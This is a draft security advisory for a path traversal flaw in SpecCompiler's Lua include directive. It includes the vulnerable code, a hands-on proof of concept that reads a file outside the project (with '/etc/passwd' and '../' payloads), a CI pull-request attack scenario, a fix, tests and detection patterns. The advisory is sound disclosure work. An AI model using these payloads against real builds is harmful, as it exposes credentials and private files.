# Security Advisory — Path traversal / arbitrary file read via the `include` directive in SpecCompiler

![CWE-22](https://img.shields.io/badge/CWE--22-555555?style=flat-square) ![PATH_TRAVERSAL](https://img.shields.io/badge/PATH_TRAVERSAL-orange?style=flat-square) ![Severity Medium](https://img.shields.io/badge/SEVERITY-Medium-orange?style=flat-square&labelColor=555555) ![Status Draft](https://img.shields.io/badge/STATUS-Draft%20%7C%20pending%20vendor%20contact-lightgrey?style=flat-square)

> **Publication date:** 12/19/2026
> **Last updated:** 12/19/2026
> **Severity:** Medium
> **CVSS:** 5.5 — `CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:N/A:N`
> **CWE:** CWE-22 — Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal')
> **Status:** Draft — reported to the maintainer on 12/19/2026 (awaiting response); CVE request in progress at VulDB
> **Affected versions:** v0.7 and earlier
> **Vendor Resolved new version:** [to be confirmed]

---

## 1. Executive summary

SpecCompiler expands a fenced code block carrying the `include` class by reading the referenced file from disk and incorporating its content into the generated document. At the analyzed commit, `include_utils.resolve_path` returned absolute paths unchanged and only collapsed `..` segments lexically, without confining the resolved path to the project root. As a result, a Markdown document that contains an `include` block pointing at an absolute path (for example `/etc/passwd`) or at a `../` path that escapes the project directory causes the target file to be read and incorporated into the build output. An attacker who can supply a document to a victim who compiles it can therefore read arbitrary files readable by the build process and, if the generated document is shared or published, exfiltrate their contents.

## 2. Affected products

- **Product:** SpecCompiler (SpecIR)
- **Analyzed version:** commit `5a3129f04436922bed55624963f3fdf6e1f86afa` (main, 2026-10-21)
- **Affected versions:** **v0.7 and earlier.** The same `include_utils.lua` / `include_handler.lua` code is present in v0.7; the unconditional acceptance of absolute paths is present at least as early as v0.1 and v0.4.
- **Vendor repository:** https://github.com/SpecIR/SpecCompiler
- **Component:** `src/pipeline/shared/include_utils.lua` (`resolve_path`), used by `src/pipeline/shared/include_handler.lua`
- **Access vector:** local build; untrusted Markdown supplied to the victim who runs `specc build`
- **Unaffected:** not assessed

## 3. Vulnerability description

The `include` directive is implemented in the shared include helpers. `iter_include_paths` extracts one path per line from the code block payload, and `resolve_path` joins the path onto the document's base directory after a purely textual normalization pass. At the analyzed commit, `resolve_path` had two defects:

1. Any path beginning with `/` was returned unchanged, so absolute paths were accepted without any restriction.
2. The only defense against traversal was a lexical `..` collapse on the joined string; no canonicalization or prefix check was performed against the project root, and residual escapes were not rejected.

The neighboring `include_handler.lua` then reads the resolved path with `read_file` and incorporates the file's content into the parsed document. There is no allow-list of extensions, no confinement to the project tree, and no rejection of paths that leave the project.

The lexical collapse is also **inconsistent**: from the project root, `../x` escapes (`./../x`), while from a subdirectory, `../../x` collapses back into the tree (`sub/x`). This matters for building a reliable proof of concept (see section 6 and section 8).

### Required conditions

- **Authentication:** none.
- **Privilege:** none; the reader is limited to what the build process can read on the local filesystem.
- **Access vector:** local. The victim must run a build (`specc build`) over a project supplied by the attacker.
- **User interaction:** required — the victim compiles the untrusted project.
- **Execution mode:** the impact described here applies to a **native** build. The default `specc` **image mode** runs in a container that mounts only the current project directory, so a read is confined to the container filesystem (for example, `/etc/passwd` inside the container, not the host's secrets). See section 4.
- **Configuration:** default behaviour; the directive is enabled by default and no opt-in protects it.

## 4. Impact

### Impact on confidentiality

**Native mode:** High. Any file readable by the user running the build can be read and incorporated into the generated document: configuration files, environment files, SSH keys, credentials, and other secrets. If the produced document is shared or published, the contents are exfiltrated with it.

**Image/container mode:** limited. The container exposes only the mounted project directory and the container's own filesystem; host secrets such as `~/.ssh` are not reachable. The primitive still allows reading files placed outside the project directory on the mounted volume and reading the container's files.

### Impact on integrity

None directly. The directive only reads content into the output.

### Impact on availability

None directly.

## 5. Classification

### CVSS

- **CVSS 3.1:** 5.5 — `CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:N/A:N`
  - `AV:L` (local) because the victim runs the build on their own machine.
  - `AC:L` because nothing beyond a well-formed `include` block is required.
  - `PR:N` because no privileges are required.
  - `UI:R` because the victim must compile the crafted project.
  - `S:U` because the impact stays within the build user's security scope.
  - `C:H/I:N/A:N` because the primitive is a file read with no direct write or denial. (In image mode the effective confidentiality impact is lower; see section 4.)
- **CVSS 4.0:** to be confirmed.

### CWE

- CWE-22 — Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal')
- CWE-73 — External Control of File Name or Path

### CAPEC

- CAPEC-126 — Path Traversal

## 6. Exploitation scenario

1. The attacker prepares a minimal project (`project.yaml` + a `.md` document) that contains an `include` block whose single line points at a sensitive path.
2. The attacker delivers the project to the victim, for example as an archive, a shared repository, or an attached directory.
3. The victim runs `specc build` on the project.
4. `resolve_path` returns the path without confinement and `include_handler` reads the file.
5. The file's content is parsed and incorporated into the generated document (HTML/DOCX).
6. The victim opens or publishes the generated document, disclosing the file's contents.

Two forms reach the same primitive:

- **Absolute path** — `include /etc/passwd` (or any readable absolute path).
- **Relative traversal** — with the document at the project root, `include ../fora.txt` reads a file one level **above** the project directory.

### Highest-impact deployment: native CI building third-party pull requests

The most severe and least objectionable scenario is a **native** CI job that builds **pull requests from third parties** and publishes the generated HTML (for example, a documentation preview per PR). In that case the **PR author** is the attacker: by adding an `include` block to a document in the PR they cause the CI runner to read files readable by the runner user and embed them into the published artifact — **without depending on the victim sharing anything**. This removes the usual "the project is trusted" objection for CI workflows that accept untrusted contributions.

## 7. Technical evidence

### Affected component (file:line)

- `src/pipeline/shared/include_utils.lua:38-53` (`resolve_path`) — absolute paths returned unchanged; `..` only textually collapsed with no confinement.
- `src/pipeline/shared/include_handler.lua:46-60` — resolved path read and content incorporated.

### Vulnerable code

`src/pipeline/shared/include_utils.lua:38-53` at commit `5a3129f0`:

```lua
function M.resolve_path(base_dir, rel_path)
    if rel_path:match("^/") then
        return rel_path
    end

    local path = base_dir .. "/" .. rel_path
    path = path:gsub("/+", "/")
    path = path:gsub("/%./", "/")

    while path:match("/[^/]+/%.%./") do
        path = path:gsub("/[^/]+/%.%./", "/")
    end
    path = path:gsub("/[^/]+/%.%.$", "")

    return path
end
```

`src/pipeline/shared/include_handler.lua:46-60`:

```lua
            for _, rel_path in ipairs(include_utils.iter_include_paths(block.text)) do
                local abs_path = include_utils.resolve_path(base_dir, rel_path)

                -- Cycle detection
                if processed[abs_path] then
                    log.error("Circular include detected: %s", abs_path)
                    error("Circular include: " .. abs_path)
                end

                -- Read included file
                local content = include_utils.read_file(abs_path)
                if not content then
                    log.error("Include file not found: %s (from %s)", abs_path, root_path)
                    error("Include file not found: " .. abs_path)
                end
```

Isolated reproduction of `resolve_path` (Lua 5.4). The result depends on **`base_dir`**, which is the directory of the document being processed (`.` for a document at the project root, `sub/` for a document in `sub/`):

```text
base_dir="."     rel="../fora.txt"       -> "./../fora.txt"     (escapes the project root)
base_dir="."     rel="../../etc/passwd"  -> "./etc/passwd"      (collapsed)
base_dir="sub/"  rel="../fora.txt"       -> "sub/../fora.txt"   (one level up, inside the tree)
base_dir="sub/"  rel="../../fora.txt"    -> "sub/fora.txt"      (collapsed; does NOT escape)
```

### Observed result

The content of the target file is **incorporated** into the generated document; because it is parsed as Markdown, its formatting may change (it is not a byte-for-byte copy). Both forms were reproduced:

- **Absolute**: `include /home/<user>/fora.txt` reads a file outside the project.
- **Relative**: with the document at the project root, `include ../fora.txt` reads `fora.txt`, a sibling of the project directory — i.e. **outside the project root**.

In both cases the generated HTML also records the resolved path in a `data-source-file` attribute on the wrapping `<div>` (for example `data-source-file="./../fora.txt"`), which is useful both as evidence and for detection.

### Screenshots

The screenshots below are produced by the manual walkthrough in section 8 (see the step mapping there).

<table>
  <tr>
    <td><img src="images/poc-01-include-absolute.png" alt="Absolute include path incorporates a file outside the project" width="480"></td>
    <td><img src="images/poc-01-include-relative.png" alt="Relative ../ include escapes the project root" width="480"></td>
  </tr>
  <tr>
    <td align="center">Absolute path (step 5)</td>
    <td align="center">Relative <code>../</code> escaping the project root (step 6)</td>
  </tr>
</table>

## 8. Proof of concept — manual walkthrough

This section is written to be executed **by hand**, one step at a time, so each step can be captured in a screenshot. Run everything as the normal build user, in an isolated test machine or container. This PoC is for the **native** mode.

> Before you start: this is a Linux/macOS `bash` walkthrough. Copy the commands exactly. After each step there is an **Expected result** block — that is the moment to take the corresponding screenshot.

**Screenshot map**

| Screenshot file | Produced by |
|---|---|
| `images/poc-01-include-absolute.png` | Step 5 (absolute include) |
| `images/poc-01-include-relative.png` | Step 6 (relative include that leaves the project) |
| `images/poc-01-fix-validation.png` | Step 8 (optional — validation of the fix) |

### Step 0 — Open a terminal and check the tools

```bash
pandoc --version | head -1
gcc --version | head -1
git --version
```

**Expected result:** each command prints a version line, for example `pandoc 3.x`.

> `pandoc` must be the distribution package (with a shared `liblua5.4`); the official static
> binary cannot load the SpecCompiler C extensions.

### Step 1 — Get the vulnerable revision

```bash
cd "$HOME"
git clone https://github.com/SpecIR/SpecCompiler.git
cd SpecCompiler
git checkout 5a3129f04436922bed55624963f3fdf6e1f86afa
git rev-parse HEAD
```

**Expected result:**
```text
5a3129f04436922bed55624963f3fdf6e1f86afa
```

### Step 2 — Build the Lua C extensions (once)

```bash
export SPECCOMPILER_HOME="$HOME/SpecCompiler"
export VENDOR="$HOME/specc-vendor"
bash "$SPECCOMPILER_HOME/scripts/build-extensions.sh" "$VENDOR"
```

**Expected result:** the build ends with
```text
  extensions ready in: /home/<user>/specc-vendor
```

### Step 3 — Export the runtime environment

```bash
export SPECCOMPILER_DIST="$VENDOR"
export LUA_PATH="$SPECCOMPILER_HOME/src/?.lua;$SPECCOMPILER_HOME/src/?/init.lua;$SPECCOMPILER_HOME/?.lua;$SPECCOMPILER_HOME/?/init.lua;$VENDOR/?.lua;$VENDOR/?/init.lua;$VENDOR/slaxml/?.lua;;"
export LUA_CPATH="$VENDOR/?.so;$VENDOR/?/?.so;;"
```

**Expected result:** no output (environment exported for this shell).

### Step 4 — Create the project and a file *outside* of it

The project lives in `~/lfi-poc`. The file we will read is placed **one level above the project**, i.e. a sibling of `lfi-poc`:

```bash
mkdir -p "$HOME/lfi-poc"
cd "$HOME/lfi-poc"

# The "secret" file lives OUTSIDE the project (a sibling of lfi-poc/).
printf 'FORA_DO_PROJETO_1234\n' > "$HOME/fora.txt"
cat "$HOME/fora.txt"
```

**Expected result:**
```text
FORA_DO_PROJETO_1234
```

Create `project.yaml`:

```bash
cat > project.yaml <<'YAML'
project:
  code: LFI
  name: include LFI PoC
template: default
output_dir: build/
doc_files:
  - doc.md
outputs:
  - format: html5
    path: www/{spec_id}.html
YAML
```

### Step 5 — Variant A: absolute include

````bash
cat > doc.md <<'MD'
# Include LFI PoC (absolute)

```include
__SECRET_PATH__
```
MD

# Inject the absolute path of the file outside the project.
sed -i "s|__SECRET_PATH__|$HOME/fora.txt|" doc.md
cat doc.md

pandoc --from markdown --to json \
  --lua-filter "$SPECCOMPILER_HOME/src/filter.lua" \
  --metadata-file project.yaml project.yaml -o /dev/null

grep -n "FORA_DO_PROJETO_1234" build/www/doc.html
````

**Expected result:**
```text
build/www/doc.html:5:<p>FORA_DO_PROJETO_1234</p>
```

The generated HTML also shows the resolved absolute path:

```html
<div data-pos="1:1-2:1" data-source-file="/home/<user>/fora.txt">
<p>FORA_DO_PROJETO_1234</p>
</div>
```

### Step 6 — Variant B: relative include that leaves the project

With the document at the **project root**, `../fora.txt` points at the sibling of the project directory — **outside the project**:

````bash
cat > doc.md <<'MD'
# Include LFI PoC (relative)

```include
../fora.txt
```
MD

cat doc.md

pandoc --from markdown --to json \
  --lua-filter "$SPECCOMPILER_HOME/src/filter.lua" \
  --metadata-file project.yaml project.yaml -o /dev/null

grep -n "FORA_DO_PROJETO_1234" build/www/doc.html
cat build/www/doc.html
````

**Expected result:**
```text
build/www/doc.html:5:<p>FORA_DO_PROJETO_1234</p>
```
and, in the HTML body:
```html
<div data-pos="1:1-2:1" data-source-file="./../fora.txt">
<p>FORA_DO_PROJETO_1234</p>
</div>
```

`fora.txt` is **not** inside `~/lfi-poc`; the include escaped the project root.

> **Screenshot 2 (`images/poc-01-include-relative.png`):** `doc.md` with `../fora.txt`, the build command, and the `grep`/`cat` showing the outside file incorporated.

### Step 7 — Why the relative case must sit at the project root

The lexical normalizer is inconsistent. Run:

```bash
lua5.4 - <<'LUA'
local function rp(base_dir, rel_path)
  if rel_path:match("^/") then return rel_path end
  local p = base_dir .. "/" .. rel_path
  p = p:gsub("/+","/"):gsub("/%./","/")
  while p:match("/[^/]+/%.%./") do p = p:gsub("/[^/]+/%.%./","/") end
  p = p:gsub("/[^/]+/%.%.$","")
  return p
end
local function row(b,r) print(string.format('  base=%-6s rel=%-16s -> %s','"'..b..'"','"'..r..'"','"'..rp(b,r)..'"')) end
print('base="." :');   row(".","../fora.txt");    row(".","../../etc/passwd")
print('base="sub/" :');row("sub/","../fora.txt"); row("sub/","../../fora.txt")
LUA
```

**Expected result:**
```text
base="." :   base="../fora.txt"      -> "./../fora.txt"     (escapes → LFI)
base="sub/" : ../../fora.txt         -> "sub/fora.txt"       (collapsed; does NOT escape)
```

From the project root, `../x` escapes; from `sub/`, `../../x` collapses back into the tree. That is why variant B places the document at the project root.

### Step 8 — Verify the fix (optional)

The fix in section 11 confines the resolved path with `realpath` and a prefix check. It must allow a legitimate include and reject `../`, absolute paths, symlinks, and sibling directories with a similar prefix (`proj-evil`):

```bash
lua5.4 - <<'LUA'
local V = os.getenv("VENDOR") or (os.getenv("HOME").."/specc-vendor")
package.cpath = V.."/?.so;"..V.."/?/?.so;;"
local uv = require("luv")
local function fix(base_dir, rel_path, project_root)
  if rel_path:match("^[/\\]") or rel_path:match("^%a:") then return nil,"absolute" end
  local root = uv.fs_realpath(project_root)
  local real = uv.fs_realpath(base_dir.."/"..rel_path)
  if not root or not real then return nil,"not found" end
  root = root:gsub("\\","/"):gsub("/+$","").."/"
  if real:gsub("\\","/"):sub(1,#root) ~= root then return nil,"escapes root" end
  return real
end
local WS="/tmp/scen_ws"; os.execute("rm -rf "..WS.."; mkdir -p "..WS.."/proj/inc "..WS.."/proj-evil")
local function w(p,s) local f=io.open(p,"w"); f:write(s); f:close() end
w(WS.."/proj/doc.md","x"); w(WS.."/proj/inc/ok.md","x"); w(WS.."/secret.txt","s"); w(WS.."/proj-evil/secret.txt","s")
os.execute("ln -sf "..WS.."/secret.txt "..WS.."/proj/link")
local ROOT=WS.."/proj"; local pass,fail=0,0
local function ck(d,b,r,exp) b=b:gsub("{WS}",WS); local g=fix(b,r,ROOT); local ok=((g~=nil)==exp)
  if ok then pass=pass+1 else fail=fail+1 end
  print(string.format("  [%s] %-38s allowed=%s",ok and "PASS" or "FAIL",d,tostring(g~=nil))) end
ck("legitimo inc/ok.md",ROOT,"inc/ok.md",true)
ck("../secret.txt (sai da raiz)",ROOT,"../secret.txt",false)
ck("/etc/passwd (absoluto)",ROOT,"/etc/passwd",false)
ck("symlink p/ fora",ROOT,"link",false)
ck("vizinho proj-evil",ROOT,"../proj-evil/secret.txt",false)
ck("../../etc/passwd",ROOT,"../../etc/passwd",false)
print(string.format("resultado: PASS=%d FAIL=%d",pass,fail))
LUA
```

**Expected result:**
```text
  [PASS] legitimo inc/ok.md                 allowed=true
  [PASS] ../secret.txt (sai da raiz)        allowed=false
  [PASS] /etc/passwd (absoluto)             allowed=false
  [PASS] symlink p/ fora                    allowed=false
  [PASS] vizinho proj-evil                  allowed=false
  [PASS] ../../etc/passwd                   allowed=false
resultado: PASS=6 FAIL=0
```

### Step 9 — Cleanup

```bash
rm -rf "$HOME/lfi-poc" "$HOME/fora.txt" /tmp/scen_ws
```

**Expected result:** no output.

### Notes and limitations

- The reproduction requires `pandoc` with the Lua 5.4 runtime and the compiled C extensions.
- The `grep` line number (`:5`) depends on the Pandoc version; the relevant part is the embedded `<p>…</p>` content.
- The relative case must keep the document at the project root (see step 7).
- This PoC targets the native mode; in image mode the container only exposes the mounted project directory (section 4).
- Do not run this against systems you do not own or are not authorized to test.

## 9. Reproduction steps (summary)

1. Create a project with `project.yaml` (`doc_files: [doc.md]`) and an `html5` output, and place the document at the project root.
2. Put a file to read **outside** the project (a sibling of the project directory).
3. Add a fenced code block with the `include` class, either an absolute path or `../<file>`.
4. Build with the `pandoc` command from step 5/6.
5. `grep` the generated `build/www/doc.html` for the file's content — it is present.

## 10. Mitigation

- Treat `include` paths as relative to the project root only; reject any absolute path (POSIX `/`, Windows `\`, or drive-letter form).
- Canonicalize the resolved path (`realpath`, resolving symlinks) and refuse any result whose prefix lies outside the project root.
- Track the resolved canonical path through recursive includes and apply the same confinement at every level.
- Document that includes are restricted to the project tree.
- Where a broader scope is genuinely needed, gate it behind an explicit, opt-in configuration flag.

## 11. Fix

Recommended change: resolve the target path with `realpath` and confine it to the project root. The function must receive the project root and the caller must handle a `nil` return (reject the include).

```lua
-- src/pipeline/shared/include_utils.lua
local uv = require("luv")

---@param base_dir string Directory of the document being processed
---@param rel_path string Include path from the block
---@param project_root string Project root (the directory holding project.yaml)
---@return string|nil real_path Canonical path inside the project, or nil
---@return string|nil error Reason when rejected
function M.resolve_path(base_dir, rel_path, project_root)
    if rel_path:match("^[/\\]") or rel_path:match("^%a:") then
        return nil, "absolute include path"
    end
    local root = uv.fs_realpath(project_root)
    local real = uv.fs_realpath(base_dir .. "/" .. rel_path)
    if not root or not real then return nil, "include not found" end
    root = root:gsub("\\", "/"):gsub("/+$", "") .. "/"
    if real:gsub("\\", "/"):sub(1, #root) ~= root then
        return nil, "include escapes project root"
    end
    return real
end
```

`src/pipeline/shared/include_handler.lua` must pass the project root and reject `nil`:

```lua
-- include_handler.lua: pass the project root (e.g. "." / ctx.project_root)
for _, rel_path in ipairs(include_utils.iter_include_paths(block.text)) do
    local abs_path, resolve_err = include_utils.resolve_path(base_dir, rel_path, project_root)
    if not abs_path then
        log.error("Rejected include '%s': %s", rel_path, resolve_err or "invalid path")
        error("Rejected include: " .. tostring(resolve_err or rel_path))
    end
    -- ... read abs_path ...
end
```

> Design note: a purely lexical guard that only checks for a leading `../` is **insufficient** —
> a path such as `./../x` is produced for `../x` from the project root and would pass such a
> check. Canonicalization against the root (as above) closes that gap and also covers symlinks.

### Implemented change

[to be completed]

## 12. Detection and indicators

- Build logs or stderr containing `Including:` entries whose resolved path points outside the project directory.
- `include` code blocks whose body is an absolute path or begins with `../`.
- Generated documents that contain sensitive files such as `/etc/passwd`, `.env`, or private keys.
- Generated HTML where a `data-source-file` attribute points outside the project (or contains `../`) — the resolved include path is embedded in the output.
- Errors mentioning `Include file not found` for paths outside the project root.

### Example log search

```bash
# Flag include resolutions that leave the expected project tree
grep -rnE "Including: /(etc|root|home|proc)/" build/ logs/ 2>/dev/null
# Flag include blocks with absolute or escaping paths in sources
grep -rnE '^\s*(/|\.\./|[A-Za-z]:\\)' --include=*.md . 2>/dev/null
```

## 13. Disclosure timeline

> Fill each row as the coordinated-disclosure process advances. Do not leave this table empty
> when submitting to a CNA — at minimum the first-notification row must be dated (see section 20).

| Date | Event |
|------|-------|
| 12/18/2026 | Vulnerability identified and reproduced in an isolated lab |
| 12/19/2026 | First notification sent to the maintainer |
| [DD/MM/YYYY] | Acknowledgement received |
| [DD/MM/YYYY] | Vulnerability validated |
| [DD/MM/YYYY] | CVE requested |
| [DD/MM/YYYY] | Fix available |
| [DD/MM/YYYY] | Advisory published |
| 12/19/2026 | Last update |

## 14. Vendor communication

- **Vendor:** SpecCompiler (SpecIR)
- **Private channel attempted:** [GitHub "Report a vulnerability" (Security tab) / maintainer email] — [to be completed]
- **Date of first notification:** 12/19/2026
- **Proposed disclosure deadline:** [DD/MM/YYYY] (e.g. 90 days from first contact)
- **Response status:** [to be completed]
- **Vendor position:** [to be completed]

## 15. Credits

The vulnerability was identified and reported by:

| Role | Name |
|------|------|
| Researcher (discovery and report) | Marcus Santos (M4r7vini) |

## 16. References

- CWE-22 — Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal'): https://cwe.mitre.org/data/definitions/22.html
- CWE-73 — External Control of File Name or Path: https://cwe.mitre.org/data/definitions/73.html
- CAPEC-126 — Path Traversal: https://capec.mitre.org/data/definitions/126.html
- OWASP — Path Traversal: https://owasp.org/www-community/attacks/Path_Traversal
- OWASP WSTG-ATHZ-01 — Testing Directory Traversal / File Include: https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/05-Authorization_Testing/01-Testing_Directory_Traversal_File_Include
- Vendor repository: https://github.com/SpecIR/SpecCompiler

## 17. Revision history

| Version | Date | Description |
|---------|------|-------------|
| 1.0 | 12/19/2026 | Initial publication |

## 18. Legal notice

This advisory is published for educational, defensive, and security-improvement purposes.

The information presented was obtained in an authorized environment and disclosed responsibly or in a coordinated manner. The author does not encourage the use of this information for unauthorized access, service disruption, privacy violations, or any illegal activity.

Use of the information in this document is the sole responsibility of the reader.

## 19. Contact

- Email: marcus.vini.gyn@gmail.com
